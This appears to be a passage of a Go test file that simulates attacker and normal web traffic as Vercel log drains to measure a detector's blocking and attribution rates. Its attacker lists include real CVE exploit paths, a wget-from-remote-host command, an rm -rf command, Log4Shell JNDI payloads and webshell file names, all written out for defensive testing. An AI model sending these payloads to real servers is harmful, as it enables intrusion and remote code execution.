			s.wait(3, 15)
		}
	}
	for range 2 { // an agent's password spray: ~1 login a second, gives up after 25-35 tries
		s := w.sess("password_spray", true, "python-requests/2.31.0", at())
		for range 25 + r.IntN(11) {
			s.do("POST", "/api/auth/callback/credentials", 401)
			s.wait(0.6, 1.4)
		}
	}
	// Mass exploitation: botnets firing a handful of CVE exploits at every host they find.
	cves := []string{"/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", "/cgi-bin/.%2e/.%2e/.%2e/.%2e/bin/sh", "/_ignition/execute-solution",
		"/index.php?s=/Index/\\think\\app/invokefunction&function=call_user_func_array&vars[0]=md5&vars[1][]=1", "/GponForm/diag_Form?images/",
		"/boaform/admin/formLogin", "/remote/fgt_lang?lang=/../../../..//////////dev/cmdb/sslvpn_websession", "/mgmt/tm/util/bash",
		"/global-protect/login.esp", "/hedwig.cgi", "/setup.cgi?next_file=netgear.cfg&todo=syscmd&cmd=rm+-rf+/tmp/*", "/shell?cd+/tmp;wget+http://1.2.3.4/x",
		"/ctrlt/DeviceManager/1", "/device.rsp?opt=sys&cmd=___S_O_S_T_R_E_A_MAX___", "/_layouts/15/ToolPane.aspx?DisplayMode=Edit&a=/ToolPane.aspx",
		"/developmentserver/metadatauploader?CONTENTTYPE=MODEL", "/api/v1/totp/user-backup-code/../../system/maintenance/archiving/cloud-server-test-connection"}
	for range 4 {
		s := w.sess("cve_spray", true, []string{"Mozilla/5.0", "", "Hello-World/1.0", "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/78.0.3904.108 Safari/537.36"}[r.IntN(4)], at())
		s.ja4 = "t13d1312h2_f57a46bbacb6_ab7e3b40a677"
		s.burst(pick(r, cves, 4+r.IntN(7)), 0.2, 2)
	}
	for range 2 {
		s := w.sess("webshell_hunter", true, chrome, at())
		s.ja4 = python
		var shells []string
		for _, n := range []string{"c99.php", "r57.php", "alfa.php", "wso.php", "shell.php", "cmd.php", "up.php", "1.php", "xleet.php", "mini.php", "b374k.php", "indoxploit.php", "leaf.php", "wp-content/plugins/wp-file-manager/lib/php/connector.minimal.php"} {
			shells = append(shells, "/"+n, "/wp-content/uploads/"+n, "/images/"+n)
		}
		s.burst(pick(r, shells, 30), 0.1, 0.6)
	}
	for range 2 { // Log4Shell spray: the payload rides in the user agent and a parameter
		s := w.sess("log4shell_spray", true, "${jndi:ldap://k"+strconv.Itoa(r.IntN(1e6))+".oast.fun/a}", at())
		for range 3 + r.IntN(4) {
			s.get(pages[r.IntN(len(pages))] + "?x=" + q("${jndi:ldap://k"+strconv.Itoa(r.IntN(1e6))+".oast.fun/a}"))
			s.wait(0.2, 1)
		}
	}
	for range 2 { // ARTEX left at its default user agent
		s := w.sess("artex_selfid", true, "artex-pentest/1.0", at())
		s.burst(recon, 0.3, 1)
		for _, phase := range [][]string{pick(r, maps, 3), pick(r, apiDisc, 8), fuzz(r, 6), pick(r, secretsP, 3)} {
			s.wait(8, 30)
			s.burst(phase, 0.3, 1.2)
		}
	}
	// Residential botnet: 40 IPs, 1-3 secret/backup probes each, over 20 minutes (known blind spot).
	{
		start := at()
		for range 40 {
			s := w.sess("residential_botnet", true, uas[r.IntN(len(uas))], start+time.Duration(r.IntN(20))*time.Minute)
			s.burst(pick(r, append(slices.Clone(secretsP), backups...), 1+r.IntN(3)), 5, 60)
		}
	}
}

// ---- Vercel: site responses, the secrets guard, the system challenge, drain delivery ----

type drainProxy struct {
	Timestamp   int64    `json:"timestamp"`
	Method      string   `json:"method"`
	Host        string   `json:"host"`
	Path        string   `json:"path"`
	UserAgent   []string `json:"userAgent"`
	Referer     string   `json:"referer,omitempty"`
	Region      string   `json:"region"`
	StatusCode  int      `json:"statusCode"`
	ClientIP    string   `json:"clientIp"`
	Scheme      string   `json:"scheme"`
	VercelCache string   `json:"vercelCache,omitempty"`
	WafAction   string   `json:"wafAction,omitempty"`
	WafRuleID   string   `json:"wafRuleId,omitempty"`
}

type drainLine struct {
	ID           string      `json:"id"`
	Message      string      `json:"message,omitempty"`
	Timestamp    int64       `json:"timestamp"`
	Source       string      `json:"source"`
	ProjectID    string      `json:"projectId"`
	DeploymentID string      `json:"deploymentId"`
	Host         string      `json:"host"`
	Path         string      `json:"path,omitempty"`
	RequestID    string      `json:"requestId"`
	Level        string      `json:"level"`
	Environment  string      `json:"environment"`
	JA4          string      `json:"ja4Digest,omitempty"`
	Proxy        *drainProxy `json:"proxy,omitempty"`
}

func (w *rWorld) status(path string) int {
	p, _, _ := strings.Cut(path, "?")
	for _, site := range sites {
		if site.name != w.site {
			continue
		}
		for _, x := range site.real {
			if strings.HasPrefix(p, x) || x == ".js.map" && strings.HasSuffix(p, x) {
				return 200
			}
		}
	}
	switch {
	case strings.HasPrefix(p, "/admin"), p == "/console":
		return 307 // to /login
	case routes[p], strings.HasPrefix(p, "/_next/image"):
		return 200
	}
	return 404
}

type rOutcome struct {
	kind                string
	bad                 bool
	requests            int
	conf                model.Confidence
	recommended, vercel bool
	reqsToDetect        int
	timeToDetect        time.Duration
	first               time.Duration
	deniedAll           int
	inc                 model.Incident // latest
	actor               *model.Attribution
}

// expected is the profile each attacker should be labelled with (trap_reader is ambiguous on purpose).
var expected = map[string]string{
	"artex_full": "ai_agent", "artex_stealth": "ai_agent", "payload_agent": "ai_agent", "nextjs_hunter": "ai_agent",
	"hexstrike_agent": "ai_agent", "pentagi_agent": "ai_agent", "nuclei_flood": "template_scanner",
	"sqlmap": "sqli_tool", "ffuf": "dir_bruteforce", "gobuster_stealth": "dir_bruteforce", "nikto": "vuln_scanner",
	"wpscan": "cms_scanner", "wp_bot": "cms_scanner|exploit_bot", "low_and_slow": "slow_scanner", "residential_botnet": "distributed", "cve_spray": "exploit_bot", "webshell_hunter": "exploit_bot", "artex_selfid": "ai_agent", "rotating_swarm": "distributed|ai_agent", // an agent's playbook split over proxies is both
	// hard_test.go
	"api_agent_quiet": "ai_agent", "browser_agent": "ai_agent", "below_challenge": "dir_bruteforce", "encoded_scanner": "secrets_harvester",
	"fake_googlebot": "fake_crawler", "ipv6_rotator": "distributed|ai_agent", "ua_rotator": "ai_agent",
}

var confRank = map[model.Confidence]int{"": 0, model.ConfNone: 0, model.ConfLow: 1, model.ConfMedium: 2, model.ConfHigh: 3}

// scale multiplies the normal traffic (a bigger site: more of every kind of visitor).
func runReality(seed uint64, scale int) map[string]*rOutcome {
	r := rand.New(rand.NewPCG(seed, 99))
	w := &rWorld{site: sites[seed%uint64(len(sites))].name, r: r, kind: map[string]string{}, bad: map[string]bool{}}
	for range scale {
		w.normal(r)
	}
	w.attackers(r)
	w.hard(r)
	slices.SortStableFunc(w.hits, func(a, b rHit) int { return int(a.at - b.at) })

	out := map[string]*rOutcome{}
	for ip, k := range w.kind {
		out[ip] = &rOutcome{kind: k, bad: w.bad[ip], first: -1}
	}
	eng := detect.New(detect.DefaultConfig())
	eng.SetCrawlers(func(string) (string, bool) { return "", false }) // ranges loaded; no simulated IP is a real crawler's
	fams := []string{}
	for _, f := range sensor.Families {
		fams = append(fams, f.ID)
	}
	eng.SetCoverage("t", rID, model.Coverage{SensorsInstalled: true, Families: fams})
	norm := telemetry.NewNormalizer(100_000)
	// The secrets guard ships on; VEYL_REALITY_GUARDS (comma-separated) models the guards Shadow Mode recommends.
	guards := map[string]bool{"secrets": true}
	for _, g := range strings.Split(os.Getenv("VEYL_REALITY_GUARDS"), ",") {
		if g != "" {
			guards[g] = true
		}
	}
	idx := telemetry.RuleIndex{}
	for g := range guards {
		idx["rule_guard_"+g] = sensor.GuardPrefix + g
	}
	var tr telemetry.Traffic

	recent := map[string][]time.Duration{} // per IP, for the system challenge
	challenged := map[string]time.Duration{}
	const batch = 5 * time.Second
	var buf, dump []byte
	dumpDir := os.Getenv("VEYL_REALITY_DUMP") // the same drain traffic, for benchmarking other detectors on it
	seq := 0
	flush := func(end time.Duration) {
		if len(buf) == 0 {
			return
		}
		if dumpDir != "" {
			dump = append(dump, buf...)
		}
		logs, _ := telemetry.ParseDrain(buf)
		buf = buf[:0]
		obs := norm.Drain(rID, rProv, rTrap, logs, idx, &tr)
		for _, inc := range eng.Process("t", rID, obs, rStart.Add(end+2*time.Second)) { // ~2 s delivery delay
			o := out[inc.Source]
			if o == nil {
				continue
			}
			o.inc = inc
			if inc.Actor != nil {
				o.actor = inc.Actor
			}
			if confRank[inc.Confidence] > confRank[o.conf] {
				o.conf = inc.Confidence
			}
			if inc.Recommend && !o.recommended {
				o.recommended, o.reqsToDetect, o.timeToDetect = true, o.requests, end-o.first
			}
			if inc.Delta == model.DeltaMitigatedByProvider || inc.Delta == model.DeltaPartial {
				o.vercel = true
			}
		}
	}
	next := batch
	for _, h := range w.hits {
		for h.at >= next {
			flush(next)
			next += batch
		}
		o := out[model.SourceKey(h.ip)]
		if o.first < 0 {
			o.first = h.at
		}
		o.requests++
		st, action, rule := h.status, "", ""
		if st == 0 {
			st = w.status(h.path)
		}
		// Vercel's system mitigation: ~40 requests in 5 s from one IP -> challenged for 10 minutes.
		rc := append(recent[h.ip], h.at)
		for len(rc) > 0 && h.at-rc[0] > 5*time.Second {
			rc = rc[1:]
		}
		recent[h.ip] = rc
		if len(rc) > 40 {
			challenged[h.ip] = h.at + 10*time.Minute
		}
		if f, _ := sensor.Match(sensor.Request{RawPath: h.path}, ""); guards[f] {
			st, action, rule = 403, "deny", "rule_guard_"+f
		}
		if until, ok := challenged[h.ip]; ok && h.at < until {
			st, action, rule = 403, "challenge", ""
		}
		if action == "deny" {
			o.deniedAll++
		}
		seq++
		ms := rStart.Add(h.at).UnixMilli()
		reqID := "fra1::" + strconv.FormatInt(int64(seq)*7919, 36) + "-" + strconv.FormatInt(ms, 10)
		px := &drainProxy{Timestamp: ms, Method: h.method, Host: rHost, Path: h.path, UserAgent: []string{h.ua}, Region: "fra1", StatusCode: st, ClientIP: h.ip, Scheme: "https", WafAction: action, WafRuleID: rule}
		src := "static"
		if p, _, _ := strings.Cut(h.path, "?"); strings.HasPrefix(p, "/api/") || st == 404 || strings.Contains(h.path, "?") {
			src = "lambda"
		} else {
			px.VercelCache = "HIT"
		}
		if action != "" {
			src = "firewall"
		}
		line := drainLine{ID: strconv.Itoa(seq), Timestamp: ms, Source: src, ProjectID: rProv, DeploymentID: "dpl_7Hq", Host: rHost, Path: h.path, RequestID: reqID, Level: "info", Environment: "production", Proxy: px}
		switch {
		case h.ja4 != "":
			line.JA4 = h.ja4
		case strings.Contains(h.ua, "Chrome"):
			line.JA4 = "t13d1516h2_8daaf6152771_02713d6af862"
		}
		b, _ := json.Marshal(line)
		buf = append(append(buf, b...), '\n')
		if src == "lambda" { // functions log too: a stdout line without proxy, and a second proxy line for the same request
			b, _ = json.Marshal(drainLine{ID: strconv.Itoa(seq) + "b", Message: "GET " + h.path + " " + strconv.Itoa(st), Timestamp: ms + 3, Source: "lambda", ProjectID: rProv, DeploymentID: "dpl_7Hq", Host: rHost, RequestID: reqID, Level: "info", Environment: "production"})
			buf = append(append(buf, b...), '\n')
			if r.IntN(3) == 0 {
				line.ID += "c"
				b, _ = json.Marshal(line)
				buf = append(append(buf, b...), '\n')
			}
		}
	}
	flush(next)
	if dumpDir != "" {
		truth := []byte("ip\tkind\tbad\tveyl_block\tveyl_conf\tveyl_actor\tveyl_reqs_to_block\n")
		for ip, o := range out {
			actor := ""
			if o.actor != nil {
				actor = o.actor.Class
			}
			truth = fmt.Appendf(truth, "%s\t%s\t%v\t%v\t%s\t%s\t%d\n", ip, o.kind, o.bad, o.recommended, o.conf, actor, o.reqsToDetect)
		}
		name := fmt.Sprintf("%s/seed-%d-x%d", dumpDir, seed, scale)
		if os.WriteFile(name+".ndjson", dump, 0o644) != nil || os.WriteFile(name+".truth.tsv", truth, 0o644) != nil {
			panic("VEYL_REALITY_DUMP: cannot write " + name)
		}
	}
	return out
}

func TestReality(t *testing.T) {
	seeds, scale := 3, 1
	if n, err := strconv.Atoi(os.Getenv("VEYL_REALITY_SEEDS")); err == nil && n > 0 {
		seeds = n
	}
	if n, err := strconv.Atoi(os.Getenv("VEYL_REALITY_SCALE")); err == nil && n > 0 {
		scale = n
	}
	began := time.Now()
	total := 0
	type agg struct {
		bad                                        bool
		units, requests, caught, vercel, high, med int
		reqs, secs                                 []int
		labelled, matchSum                         int
		labels                                     map[string]int
	}
	by := map[string]*agg{}
	correct := func(a *agg, want string) (n int) {
		for _, c := range strings.Split(want, "|") {
			n += a.labels[c]
		}
		return n
	}
	harmed := []string{}
	for seed := range uint64(seeds) {
		for ip, o := range runReality(seed+1, scale) {
			if o.kind == os.Getenv("VEYL_REALITY_EXPLAIN") && (seed == 0 || confRank[o.conf] >= 2) { // why one archetype got the score it did
				t.Logf("%s %s: %d requests, score %.0f %s, delta %s, families %v, actor %+v", o.kind, ip, o.requests, o.inc.Score, o.inc.Confidence, o.inc.Delta, o.inc.Families, o.actor)
				for _, sg := range o.inc.Signals {
					t.Logf("   %-14s %5.1f  %s", sg.ID, sg.Weight, sg.Observed)
				}
			}
			a := by[o.kind]
			if a == nil {
				a = &agg{bad: o.bad, labels: map[string]int{}}
				by[o.kind] = a
			}
			a.units++
			a.requests += o.requests
			total += o.requests
			if o.recommended {
				a.caught++
				a.reqs = append(a.reqs, o.reqsToDetect)
				a.secs = append(a.secs, int(o.timeToDetect.Seconds()))
				if !o.bad {
					harmed = append(harmed, fmt.Sprintf("seed %d %s %s", seed+1, o.kind, ip))
				}
			}
			if o.vercel {
				a.vercel++
			}
			if o.actor != nil {
				a.labelled++
				a.matchSum += o.actor.Match
				a.labels[o.actor.Class]++
			}
			switch o.conf {
			case model.ConfHigh:
				a.high++
			case model.ConfMedium:
				a.med++
			}
		}
	}
	med := func(v []int) string {
		if len(v) == 0 {
			return "—"
		}
		slices.Sort(v)
		return strconv.Itoa(v[len(v)/2])
	}
	kinds := make([]string, 0, len(by))
	for k := range by {
		kinds = append(kinds, k)
	}
	slices.SortFunc(kinds, func(a, b string) int {
		if by[a].bad != by[b].bad {
			return boolCmp(by[a].bad, by[b].bad)
		}
		return strings.Compare(a, b)
	})
	var sb strings.Builder
	el := time.Since(began)
	fmt.Fprintf(&sb, "\n%d seeds, normal traffic x%d: %d requests in %s (%.0f req/s generated, parsed, normalized and detected)\n", seeds, scale, total, el.Round(time.Millisecond), float64(total)/el.Seconds())
	fmt.Fprintf(&sb, "%-20s %-6s %6s %8s %7s %6s %6s %7s %8s %8s\n", "archetype", "truth", "units", "requests", "caught", "high", "medium", "vercel", "reqs→det", "secs→det")
	for _, k := range kinds {
		a := by[k]
		truth := "normal"
		if a.bad {
			truth = "ATTACK"
		}
		fmt.Fprintf(&sb, "%-20s %-6s %6d %8d %7s %6d %6d %7d %8s %8s\n", k, truth, a.units, a.requests, fmt.Sprintf("%d/%d", a.caught, a.units), a.high, a.med, a.vercel, med(a.reqs), med(a.secs))
	}
	fmt.Fprintf(&sb, "\nattribution of medium+ incidents\n%-20s %9s %8s %6s  %s\n", "archetype", "labelled", "correct", "match", "labels")
	for _, k := range kinds {
		a := by[k]
		if a.labelled == 0 {
			continue
		}
		var parts []string
		for c, nn := range a.labels {
			parts = append(parts, fmt.Sprintf("%s:%d", c, nn))
		}
		slices.Sort(parts)
		fmt.Fprintf(&sb, "%-20s %9s %8d %5d%%  %s\n", k, fmt.Sprintf("%d/%d", a.labelled, a.high+a.med), correct(a, expected[k]), a.matchSum/a.labelled, strings.Join(parts, " "))
	}
	t.Log(sb.String())
	for k, want := range expected {
		if a := by[k]; a != nil && a.labelled > 0 && float64(correct(a, want)) < 0.75*float64(a.labelled) {
			t.Errorf("%s: labelled %s %d of %d times, floor 75%%", k, want, correct(a, want), a.labelled)
		}
	}
	if len(harmed) > 0 {
		t.Errorf("normal visitors Veyl would have blocked: %v", harmed)
	}
	for k, a := range by {
		if !a.bad && a.high+a.med > 0 { // normal visitors must not even reach the Incidents list
			t.Errorf("%s: %d normal clients at medium or high", k, a.high+a.med)
		}
	}
	// Floors, not targets: blocked (recommended) share per attacker, and detected (medium+) for
	// the two kept below a block on purpose (a robots.txt-ignoring crawler looks like the trap reader).
	for k, floor := range map[string]float64{"artex_full": 1, "payload_agent": 1, "low_and_slow": 0.9, "artex_stealth": 0.85, "wp_bot": 0.75, "rotating_swarm": 0.7,
		"artex_selfid": 1, "webshell_hunter": 0.75, "sqlmap": 1, "hexstrike_agent": 1, "pentagi_agent": 1,
		"ipv6_rotator": 1, "browser_agent": 1, "encoded_scanner": 1, "fake_googlebot": 1, "ua_rotator": 1, "api_agent_quiet": 1, "below_challenge": 1, "glacial": 0.6} {
		if a := by[k]; float64(a.caught) < floor*float64(a.units) {
			t.Errorf("%s: blocked %d of %d, floor %.0f%%", k, a.caught, a.units, floor*100)
		}
	}
	// One request per residential proxy: blocking addresses that never return is pointless, so these are
	// flagged for review (medium). Only members whose probe was precise and off the linkable paths can be linked.
	if a := by["proxy_per_request"]; a != nil && float64(a.high+a.med) < 0.25*float64(a.units) {
		t.Errorf("proxy_per_request: linked %d of %d one-shot proxies, floor 25%%", a.high+a.med, a.units)
	}
	// Exploit sprays are blocked when correlated with other sources; alone they are flagged for review.
	for _, k := range []string{"nextjs_hunter", "trap_reader", "credential_stuffing", "password_spray", "cve_spray", "log4shell_spray"} { // flagged for review; slow credential stuffing is never blocked on its own
		if a := by[k]; a.high+a.med < a.units {
			t.Errorf("%s: detected %d of %d", k, a.high+a.med, a.units)
		}
	}
}

func boolCmp(a, b bool) int {
	if a == b {
		return 0
	}
	if !a {
		return -1
	}
	return 1
}
